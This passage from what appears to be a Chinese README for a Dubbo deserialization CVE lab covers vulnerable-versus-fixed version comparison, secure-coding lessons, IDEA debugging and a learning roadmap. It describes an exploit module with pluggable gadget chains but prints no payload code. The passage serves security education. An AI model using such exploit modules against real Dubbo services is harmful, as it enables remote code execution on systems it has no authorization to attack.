| **CVE-2023-23638** | GenericService 反序列化 | Dubbo 3.x 的新 API 变化；服务描述符（ServiceDescriptor）在泛化调用中的作用；参数类型的反序列化与 `Class.forName()` 的结合利用 |

### 六、vuln vs fixed：对比学习法

每个 CVE 模块都包含 `vuln/`（漏洞版本）和 `fixed/`（修复版本），这是刻意设计的**对比学习法**：

```
CVE-2020-1948/
├── vuln/pom.xml    → Dubbo 版本 ${dubbo-2.7.6.version}  ← 有漏洞
├── fixed/pom.xml   → Dubbo 版本 ${dubbo-2.7.7.version}  ← 已修复
└── exploit/        → 相同的攻击程序，打 vuln 成功，打 fixed 失败
```

**怎么对比学习：**

1. 先看 `vuln/pom.xml` 和 `fixed/pom.xml`，找出唯一的差异——**Dubbo 版本号不同**
2. 用 Git 查看 Dubbo 官方仓库中这两个版本之间的代码差异：
   ```bash
   git clone https://github.com/apache/dubbo.git
   cd dubbo
   git diff dubbo-2.7.6..dubbo-2.7.7 --stat  # 看哪些文件变了
   git diff dubbo-2.7.6..dubbo-2.7.7 -- dubbo-common/src/main/java/org/apache/dubbo/common/utils/SerializeSecurityManager.java
   ```
3. 重点关注修复版本的**安全加固代码**——通常是：
   - 新增了类名白名单/黑名单检查
   - 在反序列化入口加了安全检查
   - 限制了可反序列化的类型范围

**从修复中学会怎么写出安全的代码：**

| 修复方式 | Dubbo 的做法 | 你应该怎么用 |
|---------|-------------|------------|
| **白名单** | 只允许反序列化预定义的类型列表 | 在你的 API 中，永远不要接受"任意类型"的反序列化 |
| **黑名单** | 禁止已知的危险类（Runtime/ProcessBuilder...） | 黑名单不够——总有绕过方法，白名单才是根本 |
| **关闭特性** | ScriptRouter 整个功能被移除 | 不需要的功能就不要开启 |
| **认证** | 添加 Token 认证机制 | 生产环境必须启用 RPC 认证 |

### 七、IDEA 中调试本项目——开发者必备技能

**调试是理解代码最有效的方式，没有之一。** 作为开发初学者，你应该学会用断点来跟踪代码执行流程。

#### 7.1 基本设置

```
1. 用 IDEA 打开项目根目录 D:\environment\products\java\Dubbo
2. IDEA 会自动识别 Maven 项目，等待依赖下载完成
3. 在左侧 Project 面板中找到你要看的源码文件
```

#### 7.2 断点调试 Provider

```
第1步：在 IDEA 中打开 vuln Provider 的主类（比如 Cve20201948VulnApplication）
第2步：在 main() 方法上右键 → Debug 'Cve20201948VulnApplic...'
        → Provider 在 IDEA 中以调试模式启动
第3步：在关键代码行号的右侧点击，添加红色断点：
        - DubboCodec.decodeBody()  → 观察 Dubbo 协议数据包解析
        - Hessian2ObjectInput.readObject() → 观察反序列化过程
        - HashMap.put() 的调用处 → 观察 gadget 链触发
第4步：用 exploit 模块发送攻击 paylaod
第5步：IDEA 会在断点处自动暂停，这时你可以：
        - 查看当前线程的调用栈（左侧 Frames 面板）
        - 查看所有变量的值（Variables 面板）
        - 按 F8 单步执行（Step Over）
        - 按 F7 进入方法内部（Step Into）
```

#### 7.3 远程调试（生产排查必备技能）

```bash
# 在 IDEA 外启动 Provider，但加上调试端口
java -agentlib:jdwp=transport=dt_socket,server=y,suspend=n,address=5005 \
  -jar CVE-2020-1948/vuln/target/cve-2020-1948-vuln.jar

# 然后在 IDEA 中：
# Run → Edit Configurations → + → Remote JVM Debug
# Host: localhost, Port: 5005
# 点击 Debug 按钮 → 连接成功
```

这个技能在生产环境排查问题时非常有用——你不需要重启应用就能连接上去调试。

### 八、开发知识进阶路线图

既然你想在学习安全的同时补齐开发知识，这里是一个推荐的学习路径：

```
第1层：Java 基础
  ├── JVM 类加载机制（ClassLoader）
  ├── 反射（Reflection API）
  ├── 动态代理（Dynamic Proxy）
  └── Java Beans 规范（getter/setter）

第2层：构建与工程化
  ├── Maven 生命周期与依赖管理
  ├── Git 版本控制
  └── IDEA 调试技巧

第3层：框架理解
  ├── Spring Boot 自动配置原理
  ├── Dubbo RPC 框架架构
  └── 网络协议基础（TCP、Dubbo 协议、HTTP 协议）

第4层：安全视角（用安全知识反哺开发）
  ├── 序列化/反序列化安全
  ├── 输入验证与类型安全
  ├── 认证与授权
  └── 纵深防御原则

第5层：底层原理
  ├── JVM 字节码（ASM、Javassist）
  ├── 网络编程（Netty）
  └── 分布式系统一致性（ZooKeeper/ZAB 协议）
```

**建议的学习方式：**
1. 不要试图一次性理解所有概念——每复现一个 CVE，搞懂它涉及的 2-3 个知识点
2. 读到不懂的类或方法时，立刻在 IDEA 中 `Ctrl+点击` 跳转进去看源码
3. 在你理解了"为什么有漏洞"之后，立刻思考"如果是我写这段代码，我会怎么写？"
4. 把修复版本的代码和漏洞版本的代码做 diff 对比——这是最直接的学习材料

### 九、本项目中的设计决策（开发思路复盘）

作为开发者，理解"为什么这样设计"比理解"代码怎么写"更重要：

| 设计决策 | 为什么这样做 | 对应的开发原则 |
|---------|------------|--------------|
| **多模块 Maven 项目** | 每个 CVE 是独立的可运行模块，避免版本冲突 | 模块化设计（Separation of Concerns） |
| **vuln/fixed/exploit 三合一结构** | 让对比学习成为自然的操作 | 对比测试（A/B Testing） |
| **common 模块抽取共享代码** | DRY 原则——Gadget 链、API 接口只写一次 | 代码复用（Don't Repeat Yourself） |
| **GadgetChain 接口 + 多实现** | 同一套利用框架可以插入不同的 gadget 链 | 策略模式（Strategy Pattern） |
| **GadgetSelector 自动选择链** | 根据 classpath 上实际可用的库自动选择 | 运行时检测（Runtime Detection） |
| **Docker Compose 一键启动基础设施** | 消除"在我机器上能跑"的问题 | 基础设施即代码（Infrastructure as Code） |
| **每个模块用不同的 Dubbo 版本** | 精确复现漏洞存在的版本和修复的版本 | 依赖隔离（Dependency Isolation） |

---

## 参考资料

- [Apache Dubbo 官方安全公告](https://github.com/apache/dubbo/security/advisories)
- [Apache Dubbo 序列化安全指南](https://dubbo.apache.org/zh-cn/overview/tasks/develop/serialization/)
- [ysoserial](https://github.com/frohoff/ysoserial) — Java 反序列化 gadget 链集合
- [marshalsec](https://github.com/mbechler/marshalsec) — Java 序列化协议安全研究

---

> **再次声明：本项目仅供安全研究和教育目的使用。请勿对未经授权的系统使用本项目中的任何代码。**
